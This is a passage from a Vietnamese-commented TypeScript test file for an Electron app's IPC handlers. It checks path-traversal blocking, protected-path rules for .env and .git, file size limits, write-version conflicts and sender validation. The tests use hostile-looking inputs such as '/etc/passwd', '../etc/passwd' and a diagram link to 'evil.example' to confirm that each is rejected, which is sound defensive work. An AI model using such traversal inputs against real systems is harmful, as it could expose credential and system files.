    // So trên giá trị đã parse: trên Windows JSON.stringify nhân đôi dấu '\', so chuỗi thô sẽ sai.
    const stdio = JSON.parse(dataOf<{ stdio: string }>(cfg).stdio) as { mcpServers: { nexgraph: { args: string[] } } }
    expect(stdio.mcpServers.nexgraph.args).toContain(root)
    expect(dataOf<{ stdio: string }>(cfg).stdio).not.toContain('/etc/evil')
    const plan = await invoke('mcp:plan', 'codex', 'p1', '/etc/evil')
    expect(plan.ok).toBe(true)
    expect(dataOf<{ path: string }[]>(plan)[0].path.endsWith(join('.codex', 'config.toml'))).toBe(true)
    expect(await invoke('mcp:plan', '__proto__', 'p1')).toMatchObject({ ok: false })
    await invoke('hook:install', 'p1', '/etc/evil')
    expect(dataOf<string>(await invoke('hook:status', 'p1'))).toBe('on')
    expect(await invoke('mcp:start-http', 'p1', '/etc/evil')).toMatchObject({ ok: true })
    expect(h.mcpStarts.at(-1)).toEqual(['p1', root])
  })
})

describe('IPC: đọc tệp nhị phân trong dự án', () => {
  it('preload chuyển yêu cầu và lỗi qua IPC', async () => {
    expect(h.exposed?.[0]).toBe('nexgraph')
    const api = h.exposed?.[1] as NexGraphApi
    writeFileSync(join(root, 'binary-bridge.png'), Buffer.from([0x00, 0xff, 0x80]))
    expect(await api.fs.readBinary!('p1', 'binary-bridge.png')).toEqual({ data: 'AP+A', size: 3 })
    await expect(api.fs.readBinary!('nope', 'binary-bridge.png'))
      .rejects.toMatchObject({ code: 'unknown_project' })
  })

  it('trả byte gốc dưới dạng base64 và chọn đúng gốc theo projectId', async () => {
    writeFileSync(join(root, 'binary.png'), Buffer.from([0x00, 0x89, 0xff, 0x0a]))
    writeFileSync(join(root2, 'binary.png'), Buffer.from([0xff]))
    writeFileSync(join(root, 'empty.png'), '')
    expect(await invoke('fs:read-binary', 'p1', 'binary.png')).toEqual({
      ok: true, data: { data: 'AIn/Cg==', size: 4 }
    })
    expect(await invoke('fs:read-binary', 'p2', 'binary.png')).toEqual({
      ok: true, data: { data: '/w==', size: 1 }
    })
    expect(await invoke('fs:read-binary', 'p1', 'empty.png')).toEqual({
      ok: true, data: { data: '', size: 0 }
    })
    expect(await invoke('fs:read-binary', 'p1', 'missing.png'))
      .toMatchObject({ ok: false, error: { code: 'file_not_found' } })
  })

  it('từ chối project lạ, đường dẫn ngoài và đường dẫn được bảo vệ kể cả qua symlink', async () => {
    const protectedDir = join(root, '.nexgraph')
    mkdirSync(protectedDir, { recursive: true })
    writeFileSync(join(protectedDir, 'secret.png'), 'secret')
    symlinkSync(root2, join(root, 'binary-outside'), process.platform === 'win32' ? 'junction' : 'dir')
    symlinkSync(protectedDir, join(root, 'binary-secret'), process.platform === 'win32' ? 'junction' : 'dir')
    expect(await invoke('fs:read-binary', 'nope', 'binary.png'))
      .toMatchObject({ ok: false, error: { code: 'unknown_project' } })
    for (const path of ['../proj2/binary.png', join(root2, 'binary.png'), 'binary-outside/binary.png']) {
      expect(await invoke('fs:read-binary', 'p1', path))
        .toMatchObject({ ok: false, error: { code: 'outside_project' } })
    }
    for (const path of ['.nexgraph/secret.png', '.opencode/secret.png', '.env', 'binary-secret/secret.png']) {
      expect(await invoke('fs:read-binary', 'p1', path))
        .toMatchObject({ ok: false, error: { code: 'protected_path' } })
    }
    for (const path of ['.opencode/opencode.json', '.opencode/plugins/evil.js']) {
      expect(await invoke('fs:read', 'p1', path)).toMatchObject({ ok: false, error: { code: 'protected_path' } })
      expect(await invoke('fs:write', 'p1', path, '{}', { eol: '\n', bom: false, expectedVersion: null })).toMatchObject({ ok: false, error: { code: 'protected_path' } })
    }
  })

  it('chấp nhận đúng 50 MiB và từ chối tệp lớn hơn', async () => {
    const path = join(root, 'binary-limit.png')
    writeFileSync(path, '')
    try {
      truncateSync(path, 50 * 1024 * 1024)
      const result = await invoke('fs:read-binary', 'p1', 'binary-limit.png')
      expect(result.ok).toBe(true)
      const binary = dataOf<{ data: string; size: number }>(result)
      expect(binary.size).toBe(50 * 1024 * 1024)
      expect(binary.data).toHaveLength(69905068)
      expect(binary.data.startsWith('AAAA')).toBe(true)
      expect(binary.data.endsWith('AAA=')).toBe(true)
      truncateSync(path, 50 * 1024 * 1024 + 1)
      expect(await invoke('fs:read-binary', 'p1', 'binary-limit.png'))
        .toMatchObject({ ok: false, error: { code: 'too_large' } })
    } finally {
      unlinkSync(path)
    }
  }, 15000)
})

it('fs:write yêu cầu phiên bản tệp và giữ thay đổi mới trên đĩa khi nhận bản cũ', async () => {
  const name = 'versioned.ts'
  const path = join(root, name)
  const format = { eol: '\n', bom: false }
  writeFileSync(path, 'bản gốc')
  const { version } = dataOf<{ version: string }>(await invoke('fs:read', 'p1', name))
  expect(version).toBeTruthy()
  const creation = await invoke('fs:write', 'p1', name, 'ghi đè', { ...format, expectedVersion: null })
  const unversioned = await invoke('fs:write', 'p1', name, 'ghi đè', format)
  expect(creation).toMatchObject({ ok: false, error: { code: 'conflict' } })
  expect(unversioned).toMatchObject({ ok: false, error: { code: 'conflict' } })
  writeFileSync(path, 'bản trên đĩa')
  const stale = await invoke('fs:write', 'p1', name, 'ghi đè', { ...format, expectedVersion: version })
  expect(stale).toMatchObject({ ok: false, error: { code: 'conflict' } })
  expect(readFileSync(path, 'utf8')).toBe('bản trên đĩa')
})

describe('IPC: xuất chỉ dùng thư mục đã chọn trong main', () => {
  it('export:run bỏ outDir lạ; reveal chỉ cho path trong gốc dự án hoặc thư mục xuất', async () => {
    h.showOpenDialog.mockResolvedValueOnce({ canceled: false, filePaths: [exportDir] })
    expect(await invoke('export:pick-dir', 'p1', '/etc/evil')).toMatchObject({ ok: true, data: exportDir })
    expect(await invoke('export:run', 'p1', 'html', { kind: 'all' }, '/etc/evil')).toMatchObject({ ok: true })
    expect(h.exports.at(-1)).toEqual(['p1', 'html', { kind: 'all' }, exportDir])
    expect(await invoke('export:run', 'p2', 'html', { kind: 'all' })).toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invoke('export:reveal', 'p1', join(exportDir, 'a.html'))).toMatchObject({ ok: true })
    expect(await invoke('export:reveal', 'p1', join(root, 'a.ts'))).toMatchObject({ ok: true })
    expect(await invoke('export:reveal', 'p1', '/etc/passwd')).toMatchObject({ ok: false, error: { code: 'outside_project' } })
    expect(await invoke('export:reveal', 'nope', '/etc/passwd')).toMatchObject({ ok: false, error: { code: 'unknown_project' } })
    expect(h.showItemInFolder).toHaveBeenCalledTimes(2)
  })

  it('giữ tùy chọn đổi trong lúc hộp chọn thư mục xuất còn mở', async () => {
    let choose!: (result: { canceled: boolean; filePaths: string[] }) => void
    let opened!: () => void
    const opening = new Promise<void>((resolve) => { opened = resolve })
    h.showOpenDialog.mockImplementationOnce(() => new Promise((resolve) => {
      choose = resolve
      opened()
    }))
    const picking = invoke('export:pick-dir', 'p1')
    await opening
    const prefs = join(h.userData, 'prefs.json')
    writeFileSync(prefs, JSON.stringify({ aiSelectedModel: { provider: 'example', id: 'm1' } }))
    choose({ canceled: false, filePaths: [exportDir] })
    expect(await picking).toMatchObject({ ok: true, data: exportDir })
    expect(JSON.parse(readFileSync(prefs, 'utf8'))).toEqual({
      aiSelectedModel: { provider: 'example', id: 'm1' },
      'exportDir:p1': exportDir
    })
  })

  it('export:png nhớ thư mục xuất theo dự án, chưa lưu thì về Downloads', async () => {
    h.window = { webContents: { capturePage: vi.fn(async () => ({ toPNG: () => new Uint8Array() })), send: vi.fn() } }
    h.showOpenDialog.mockResolvedValueOnce({ canceled: false, filePaths: [exportDir] })
    expect(await invoke('export:pick-dir', 'p1')).toMatchObject({ ok: true, data: exportDir })
    h.showSaveDialog.mockResolvedValueOnce({ canceled: true })
    expect(await invoke('export:png', 'p1', { x: 1, y: 2, width: 3, height: 4 })).toMatchObject({ ok: true, data: null })
    expect(h.showSaveDialog).toHaveBeenLastCalledWith(h.window, expect.objectContaining({ defaultPath: join(exportDir, 'nexgraph.png') }))
    h.showSaveDialog.mockResolvedValueOnce({ canceled: true })
    expect(await invoke('export:png', 'p2', { x: 1, y: 2, width: 3, height: 4 })).toMatchObject({ ok: true, data: null })
    expect(h.showSaveDialog).toHaveBeenLastCalledWith(h.window, expect.objectContaining({ defaultPath: join('/tmp', 'nexgraph.png') }))
  })
})

describe('menu hệ thống (PR #49): IPC ngôn ngữ và chọn tệp', () => {
  it('app-menu:set-locale chỉ nhận vi/en, mã lạ bị từ chối', async () => {
    expect(await invokeAs(appEvent, 'app-menu:set-locale', 'fr')).toMatchObject({ ok: false, error: { code: 'bad_locale' } })
    expect(await invokeAs(appEvent, 'app-menu:set-locale', null)).toMatchObject({ ok: false, error: { code: 'bad_locale' } })
    expect(h.rebuildMenu).not.toHaveBeenCalled()
    expect(await invokeAs(appEvent, 'app-menu:set-locale', 'en')).toMatchObject({ ok: true })
    expect(h.rebuildMenu).toHaveBeenCalledWith('en')
  })

  it('app-menu:sync-accelerators xác thực map phím tắt và dựng lại menu', async () => {
    h.rebuildMenu.mockClear()
    expect(await invokeAs(appEvent, 'app-menu:sync-accelerators', null)).toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'app-menu:sync-accelerators', ['mod+s'])).toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'app-menu:sync-accelerators', { 'file.save': 123 })).toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(h.rebuildMenu).not.toHaveBeenCalled()
    expect(await invokeAs(appEvent, 'app-menu:sync-accelerators', { 'file.save': 'mod+s', 'view.pages': 'mod+k 0' })).toMatchObject({ ok: true })
    expect(h.rebuildMenu).toHaveBeenCalledTimes(1)
  })

  it('window:toggle-fullscreen và window:zoom điều khiển cửa sổ an toàn theo tham số hợp lệ', async () => {
    expect(await invokeAs(appEvent, 'window:zoom', 'huge')).toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'window:zoom', null)).toMatchObject({ ok: false, error: { code: 'bad_param' } })

    const previous = h.window
    let full = false
    let zoom = 0
    const win = {
      isDestroyed: () => false,
      isFullScreen: () => full,
      setFullScreen: vi.fn((next: boolean) => { full = next }),
      webContents: {
        isDestroyed: () => false,
        getZoomLevel: () => zoom,
        setZoomLevel: vi.fn((next: number) => { zoom = next })
      }
    }
    h.window = win
    try {
      expect(await invokeAs(appEvent, 'window:toggle-fullscreen')).toMatchObject({ ok: true, data: true })
      expect(win.setFullScreen).toHaveBeenLastCalledWith(true)
      expect(await invokeAs(appEvent, 'window:toggle-fullscreen')).toMatchObject({ ok: true, data: false })
      expect(win.setFullScreen).toHaveBeenLastCalledWith(false)

      expect(await invokeAs(appEvent, 'window:zoom', 'in')).toMatchObject({ ok: true, data: 0.5 })
      expect(await invokeAs(appEvent, 'window:zoom', 'in')).toMatchObject({ ok: true, data: 1 })
      expect(await invokeAs(appEvent, 'window:zoom', 'out')).toMatchObject({ ok: true, data: 0.5 })
      expect(await invokeAs(appEvent, 'window:zoom', 'reset')).toMatchObject({ ok: true, data: 0 })
    } finally {
      h.window = previous
    }
  })

  it('window:titlebar-colors chỉ nhận mã màu đơn giản', async () => {
    expect(await invokeAs(appEvent, 'window:titlebar-colors', { color: 'url(x)', symbolColor: '#fff' })).toMatchObject({ ok: false, error: { code: 'bad_color' } })
    expect(await invokeAs(appEvent, 'window:titlebar-colors', null)).toMatchObject({ ok: false, error: { code: 'bad_color' } })
    // Cửa sổ giả đủ hàm: trên Windows/Linux kênh này gọi thật vào cửa sổ, macOS bỏ qua (không có overlay).
    const previous = h.window
    const win = { isDestroyed: () => false, setTitleBarOverlay: vi.fn(), setBackgroundColor: vi.fn() }
    h.window = win
    try {
      expect(await invokeAs(appEvent, 'window:titlebar-colors', { color: '#181a21', symbolColor: 'rgb(170, 168, 183)' })).toMatchObject({ ok: true })
      expect(win.setTitleBarOverlay).toHaveBeenCalledTimes(process.platform === 'darwin' ? 0 : 1)
    } finally {
      h.window = previous
    }
  })

  it('file:pick-open chỉ trả đường dẫn từ hộp thoại; relative chỉ khi nằm trong dự án', async () => {
    h.showOpenDialog.mockResolvedValueOnce({ canceled: false, filePaths: [join(root, 'a.ts')] })
    expect(await invokeAs(appEvent, 'file:pick-open', 'p1')).toMatchObject({ ok: true, data: { path: join(root, 'a.ts'), relative: 'a.ts' } })
    // Tệp ngoài dự án vẫn mở được (người dùng tự chọn trong hộp thoại) nhưng không có relative.
    h.showOpenDialog.mockResolvedValueOnce({ canceled: false, filePaths: ['/etc/passwd'] })
    const outside = await invokeAs(appEvent, 'file:pick-open', 'p1')
    expect(outside).toMatchObject({ ok: true, data: { path: '/etc/passwd' } })
    expect(dataOf<{ relative?: string }>(outside).relative).toBeUndefined()
    // projectId lạ: không suy được root nên chỉ trả path, không lỗi.
    h.showOpenDialog.mockResolvedValueOnce({ canceled: false, filePaths: ['/etc/hosts'] })
    expect(await invokeAs(appEvent, 'file:pick-open', 'nope')).toMatchObject({ ok: true, data: { path: '/etc/hosts' } })
    h.showOpenDialog.mockResolvedValueOnce({ canceled: true, filePaths: [] })
    expect(await invokeAs(appEvent, 'file:pick-open')).toMatchObject({ ok: true, data: null })
  })

  it('[NEX-auth-nonblock] kênh nex:* từ chối tham số sai kiểu trước khi chạm sidecar', async () => {
    const bad: [string, unknown[]][] = [
      ['nex:select-model', [1, 'm']], ['nex:select-model', ['p', 123]], ['nex:select-model', ['p', 'm'.repeat(1025)]],
      ['nex:auth-start', ['openai', 'oauth', ['mảng']]], ['nex:auth-start', [{}, 'oauth']],
      ['nex:auth-status', ['x', 'openai', 'a1']], ['nex:auth-status', ['oauth', 'openai', 7]],
      ['nex:auth-cancel', ['oauth', 'o'.repeat(600), 'a1']], ['nex:auth-logout', [null]],
      ['nex:save-key', ['openai', 42]],
      ['nex:auth-start', ['openai', 'oauth', { url: 'x'.repeat(5000) }]], ['nex:auth-start', ['openai', 'oauth', { nested: {} }]],
      // [NEX-auth-legacy-ipc] Kênh khoá API cũ cùng mức kiểm với nex:save-key.
      ['auth:set-key', ['openai', 42]], ['auth:set-key', [{}, 'sk']], ['auth:set-key', ['openai', 'k'.repeat(9000)]],
      ['auth:remove-key', [null]], ['auth:remove-custom', [['x']]],
      ['auth:save-custom', ['x']], ['auth:save-custom', [{ id: 'x', label: 'L', model: 'm' }]],
      ['auth:save-custom', [{ id: 'x', label: 'L', model: 'm', baseUrl: 'https://a', extra: { deep: 1 } }]],
      ['auth:save-custom', [{ id: 'x', label: 'L', model: 'm', baseUrl: 'https://a' }, 7]]
    ]
    for (const [channel, args] of bad)
      expect(await invokeAs(appEvent, channel, ...args), `${channel} ${JSON.stringify(args)}`)
        .toMatchObject({ ok: false, error: { code: 'bad_param' } })
  })

  it('kênh mới từ chối event không phải khung chính của cửa sổ app', async () => {
    for (const channel of ['engine:status', 'engine:restart', 'app-menu:set-locale', 'file:pick-open', 'window:open-new', 'app-menu:popup', 'window:titlebar-colors', 'nex:select-model', 'nex:auth-status', 'auth:set-key', 'auth:remove-key', 'auth:save-custom', 'auth:remove-custom']) {
      expect(await invokeAs({}, channel, 'en')).toMatchObject({ ok: false, error: { code: 'forbidden_sender' } })
      expect(await invokeAs({ sender: { mainFrame }, senderFrame: {} }, channel, 'en'))
        .toMatchObject({ ok: false, error: { code: 'forbidden_sender' } })
    }
    // <webview> guest không thuộc BrowserWindow.fromWebContents cũng phải bị chặn ở engine:status / engine:restart.
    h.engineStatus.mockClear()
    h.engineRestart.mockClear()
    const webviewEvent = { sender: { mainFrame, untrusted: true }, senderFrame: mainFrame }
    expect(await invokeAs(webviewEvent, 'engine:status')).toMatchObject({ ok: false, error: { code: 'forbidden_sender' } })
    expect(await invokeAs(webviewEvent, 'engine:restart')).toMatchObject({ ok: false, error: { code: 'forbidden_sender' } })
    expect(h.engineStatus).not.toHaveBeenCalled()
    expect(h.engineRestart).not.toHaveBeenCalled()

    // Cửa sổ chính hợp lệ gọi qua preload `call()` nhận dữ liệu đã mở gói.
    const api = h.exposed?.[1] as NexGraphApi
    expect(await api.engine.status()).toMatchObject({ state: 'ready', engineVersion: '0.2.0' })
    await expect(api.engine.restart()).resolves.toBeUndefined()
    expect(h.engineStatus).toHaveBeenCalledOnce()
    expect(h.engineRestart).toHaveBeenCalledOnce()
  })

  it('agent:verify-citation-click từ chối sender lạ, project lạ và citation sai kiểu', async () => {
    expect(await invokeAs({}, 'agent:verify-citation-click', 'p1', { file: 'a.ts', start: 1, end: 2 }))
      .toMatchObject({ ok: false, error: { code: 'forbidden_sender' } })
    expect(await invokeAs(appEvent, 'agent:verify-citation-click', 'nope', { file: 'a.ts', start: 1, end: 2 }))
      .toMatchObject({ ok: false, error: { code: 'unknown_project' } })
    for (const bad of [null, [], { file: '', start: 1, end: 2 }, { file: 'a.ts', start: 0, end: 2 }, { file: 'a.ts', start: 5, end: 2 }]) {
      expect(await invokeAs(appEvent, 'agent:verify-citation-click', 'p1', bad))
        .toMatchObject({ ok: false, error: { code: 'bad_param' } })
    }
  })

  it('M1.3c: graph:flow, graph:topo-order, graph:edge-evidence và overview:get kiểm tra chặt chẽ tham số đầu vào', async () => {
    for (const badFlowId of [0, -1, 1.5, NaN, '7']) {
      expect(await invokeAs(appEvent, 'graph:flow', 'p1', badFlowId)).toMatchObject({ ok: false, error: { code: 'bad_param' } })
    }
    expect(await invokeAs(appEvent, 'graph:flow', 'p1', 7, { view: 'invalid' })).toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'graph:flow', 'p1', 7, { depth: 0 })).toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'graph:topo-order', 'p1', 'execution', 20, { goal: 'hack' })).toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'graph:topo-order', 'p1', 'execution', 20, { flow_id: 0 })).toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'graph:edge-evidence', 'p1', null)).toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'graph:edge-evidence', 'p1', { sourceId: '', targetId: 'b' })).toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'graph:edge-evidence', 'p1', { sourceId: 'a', targetId: 'b', line: 0 })).toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'overview:get', 'p1', { goal: 'nope' })).toMatchObject({ ok: false, error: { code: 'bad_param' } })
  })

  it('G007: graph:affected kiểm tra sender, projectId, seed/options và clamp depth 1..3', async () => {
    expect(await invokeAs({}, 'graph:affected', 'p1', { seed: 'D' })).toMatchObject({ ok: false, error: { code: 'forbidden_sender' } })
    for (const badPid of ['', ' ', '../p2', 'a/b', 'a\\b']) {
      expect(await invokeAs(appEvent, 'graph:affected', badPid, { seed: 'D' })).toMatchObject({ ok: false, error: { code: 'bad_param' } })
    }
    for (const badOpts of [
      null,
      [],
      {},
      { seed: '' },
      { seed: '   ' },
      { seed: [] },
      { seed: ['D', ''] },
      { seed: 'D', depth: Number.NaN },
      { seed: 'D', relation_filter: 123 },
      { seed: 'D', exclude_hubs: 'yes' },
      { seed: 'D', exclude_hubs_percentile: 101 },
      { seed: 'D', include_http: 'true' }
    ]) {
      expect(await invokeAs(appEvent, 'graph:affected', 'p1', badOpts)).toMatchObject({ ok: false, error: { code: 'bad_param' } })
    }

    h.affectedCalls.length = 0
    expect(await invokeAs(appEvent, 'graph:affected', 'p1', { seed: ['D', 'E'], depth: 6, include_http: false })).toMatchObject({ ok: true })
    expect(h.affectedCalls.at(-1)).toEqual(['p1', { seed: ['D', 'E'], depth: 3, include_http: false }])

    expect(await invokeAs(appEvent, 'graph:affected', 'p1', { seed: 'D', depth: 0, relation_filter: ['CALLS'] })).toMatchObject({ ok: true })
    expect(h.affectedCalls.at(-1)).toEqual(['p1', { seed: 'D', depth: 1, relation_filter: ['CALLS'] }])
  })

  it('G008: agent:preview-context kiểm tra sender, projectId và tham số mảng ngữ cảnh', async () => {
    expect(await invokeAs({}, 'agent:preview-context', 'p1', [])).toMatchObject({ ok: false, error: { code: 'forbidden_sender' } })
    expect(await invokeAs(appEvent, 'agent:preview-context', 'nope', [])).toMatchObject({ ok: false, error: { code: 'unknown_project' } })
    expect(await invokeAs(appEvent, 'agent:preview-context', 'p1', { notAnArray: true })).toMatchObject({ ok: false, error: { code: 'bad_param' } })
  })

  it('M2.1-int: kiểm tra biên IPC và validateDiagram cho Wave 1', async () => {
    expect(await invokeAs({}, 'graph-pages:validate-diagram', 'p1', { source: 'flowchart TD\nA-->B' }))
      .toMatchObject({ ok: false, error: { code: 'forbidden_sender' } })
    expect(await invokeAs(appEvent, 'graph-pages:validate-diagram', 'nope', { source: 'flowchart TD\nA-->B' }))
      .toMatchObject({ ok: false, error: { code: 'unknown_project' } })
    expect(await invokeAs(appEvent, 'graph-pages:validate-diagram', 'p1', null))
      .toMatchObject({ ok: false, error: { code: 'bad_param' } })

    const validDiagram = await invokeAs(appEvent, 'graph-pages:validate-diagram', 'p1', {
      source: 'flowchart TD\nA[Start] --> B[End]'
    })
    expect(validDiagram).toMatchObject({ ok: true, data: { valid: true, edgeCount: 1 } })

    const badDiagram = await invokeAs(appEvent, 'graph-pages:validate-diagram', 'p1', {
      source: 'flowchart TD\nA --> B\nclick A "https://evil.example/x"'
    })
    expect(badDiagram).toMatchObject({ ok: true, data: { valid: false, line: 3 } })

    expect(await invokeAs(appEvent, 'graph:semantic-twin', 'p1', {})).toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'graph:semantic-twin', 'p1', { nodeId: 'a', file: 'b.ts' }))
      .toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'graph:implementations', 'p1', {})).toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'graph:symbol-profile', 'p1', {})).toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'graph:file-outline', 'p1', '')).toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'graph:file-grep', 'p1', {})).toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'index:start', 'p1', { precisionMode: 'scip', existingScipPath: '../outside.scip' }))
      .toMatchObject({ ok: false, error: { code: 'outside_project' } })
    expect(await invokeAs(appEvent, 'index:start', 'p1', { precisionMode: 'scip', existingScipPath: join(root2, 'index.scip') }))
      .toMatchObject({ ok: false, error: { code: 'outside_project' } })
    expect(await invokeAs(appEvent, 'index:start', 'p1', { precisionMode: 'scip', existingScipPath: '.env' }))
      .toMatchObject({ ok: false, error: { code: 'protected_path' } })
    expect(await invokeAs(appEvent, 'index:start', 'p1', { precisionMode: 'scip', existingScipPath: join(root, '.env') }))
      .toMatchObject({ ok: false, error: { code: 'protected_path' } })
    expect(await invokeAs(appEvent, 'index:start', 'p1', { precisionMode: 'scip', existingScipPath: '.git/index.scip' }))
      .toMatchObject({ ok: false, error: { code: 'protected_path' } })
    expect(await invokeAs(appEvent, 'index:start', 'p1', { precisionMode: 'scip', existingScipPath: join(root, '.git', 'index.scip') }))
      .toMatchObject({ ok: false, error: { code: 'protected_path' } })
    expect(await invokeAs(appEvent, 'index:start', 'p1', {
      precisionMode: 'scip',
      sources: { scipFiles: ['../outside.scip'] }
    })).toMatchObject({ ok: false, error: { code: 'outside_project' } })
    expect(await invokeAs(appEvent, 'index:start', 'p1', {
      precisionMode: 'scip',
      sources: { scipFiles: ['.git/index.scip'] }
    })).toMatchObject({ ok: false, error: { code: 'protected_path' } })
  })

  it('M2.2-int: graph:community, graph:callers, agent:read-artifact, agent:session-activity và agent:simulate-context-budget kiểm chặt biên & chéo session', async () => {
    const { defaultArtifactStore } = await import('../src/main/features/agent/artifacts')
    defaultArtifactStore.openSession('p1', 'sess-a')
    defaultArtifactStore.openSession('p1', 'sess-b')
    const large = Array.from({ length: 1200 }, (_, i) => `line-${i}: ok`).join('\n')
    const stored = defaultArtifactStore.storeFilteredOutput({
      projectId: 'p1',
      sessionId: 'sess-a',
      toolName: 'bash',
      rawOutput: large
    })
    expect(stored.meta).not.toBeNull()
    const artifactId = stored.meta!.artifactId

    expect(await invokeAs({}, 'agent:read-artifact', 'p1', 'sess-a', artifactId, 0))
      .toMatchObject({ ok: false, error: { code: 'forbidden_sender' } })
    expect(await invokeAs(appEvent, 'agent:read-artifact', 'nope', 'sess-a', artifactId, 0))
      .toMatchObject({ ok: false, error: { code: 'unknown_project' } })
    expect(await invokeAs(appEvent, 'agent:read-artifact', 'p1', 'sess-a', '../etc/passwd', 0))
      .toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'agent:read-artifact', 'p1', 'sess-b', artifactId, 0))
      .toMatchObject({ ok: false, error: { code: 'artifact_forbidden' } })
    expect(await invokeAs(appEvent, 'agent:read-artifact', 'p1', 'sess-a', artifactId, 0))
      .toMatchObject({ ok: true, data: { artifactId, projectId: 'p1', sessionId: 'sess-a' } })

    expect(await invokeAs({}, 'agent:session-activity', 'p1', 'sess-a'))
      .toMatchObject({ ok: false, error: { code: 'forbidden_sender' } })
    expect(await invokeAs(appEvent, 'agent:session-activity', 'nope', 'sess-a'))
      .toMatchObject({ ok: false, error: { code: 'unknown_project' } })

    expect(await invokeAs({}, 'agent:simulate-context-budget', 'p1', { items: [] }))
      .toMatchObject({ ok: false, error: { code: 'forbidden_sender' } })
    expect(await invokeAs(appEvent, 'agent:simulate-context-budget', 'nope', { items: [] }))
      .toMatchObject({ ok: false, error: { code: 'unknown_project' } })
    expect(await invokeAs(appEvent, 'agent:simulate-context-budget', 'p1', {
      items: [{ kind: 'file', file: 'a.ts' }],
      exclude: ['a.ts'],
      tokenBudget: 4000
    }))
      .toMatchObject({ ok: true, data: { simulation: true, excludedFiles: ['a.ts'] } })

    expect(await invokeAs(appEvent, 'graph:architecture', 'p1', { view: 'hack' }))
      .toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'graph:community', '../p2', 'c1'))
      .toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'graph:community', 'p1', ''))
      .toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'graph:callers', 'p1', {}))
      .toMatchObject({ ok: false, error: { code: 'bad_param' } })
  })

  it('M2.3-int: kiểm tra biên IPC và an toàn cho G014, G017, G021 và R1 wiring', async () => {
    // G014: graph:paths, graph:cycles, graph:topo-order
    expect(await invokeAs(appEvent, 'graph:paths', 'p1', ['a']))
      .toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'graph:paths', 'p1', ['a', 'b'], { alternatives: 99 }))
      .toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'graph:cycles', 'p1', { scope: 'invalid' }))
      .toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'graph:topo-order', 'p1', 'execution', 50, { scope: 'invalid' }))
      .toMatchObject({ ok: false, error: { code: 'bad_param' } })

    // G017: study:trails, graph-pages:local-wiki, @study.trail & R1 @diagram.validate
    expect(await invokeAs({}, 'study:trails', 'p1'))
      .toMatchObject({ ok: false, error: { code: 'forbidden_sender' } })
    expect(await invokeAs(appEvent, 'study:trails', '../bad'))
      .toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'study:trails', 'nope'))
      .toMatchObject({ ok: false, error: { code: 'unknown_project' } })
    expect(await invokeAs(appEvent, 'study:trails', 'p1'))
      .toMatchObject({ ok: true, data: [] })
    expect(await invokeAs(appEvent, 'study:save-trail', 'p1', null))
      .toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'study:resolve-trail-step', 'p1', 't1', -1, 'n1'))
      .toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'study:grade-challenge', 'p1', '', 'n1'))
      .toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs({}, 'graph-pages:local-wiki', 'p1'))
      .toMatchObject({ ok: false, error: { code: 'forbidden_sender' } })
    expect(await invokeAs(appEvent, 'graph-pages:local-wiki', 'nope'))
      .toMatchObject({ ok: false, error: { code: 'unknown_project' } })

    // G021: agent:tool-policy, agent:get-workspace-trust, agent:set-workspace-trust, agent:reopen-approval
    expect(await invokeAs({}, 'agent:tool-policy', 'p1'))
      .toMatchObject({ ok: false, error: { code: 'forbidden_sender' } })
    expect(await invokeAs(appEvent, 'agent:tool-policy', 'nope'))
      .toMatchObject({ ok: false, error: { code: 'unknown_project' } })
    const policyRes = await invokeAs(appEvent, 'agent:tool-policy', 'p1')
    expect(policyRes).toMatchObject({
      ok: true,
      data: { metadataOnly: true, subagentEnabled: true, workspaceTrust: { trusted: false, level: 'restricted' } }
    })
    expect(JSON.stringify(policyRes)).not.toContain('sk-')

    expect(await invokeAs({}, 'agent:set-workspace-trust', 'p1', true))
      .toMatchObject({ ok: false, error: { code: 'forbidden_sender' } })
    expect(await invokeAs(appEvent, 'agent:set-workspace-trust', 'p1', 'yes'))
      .toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'agent:set-workspace-trust', 'p1', true))
      .toMatchObject({ ok: true, data: { trusted: true, level: 'trusted' } })
    expect(await invokeAs(appEvent, 'agent:get-workspace-trust', 'p1'))
      .toMatchObject({ ok: true, data: { trusted: true, level: 'trusted' } })
    // Đặt lại về restricted cho sạch trạng thái test.
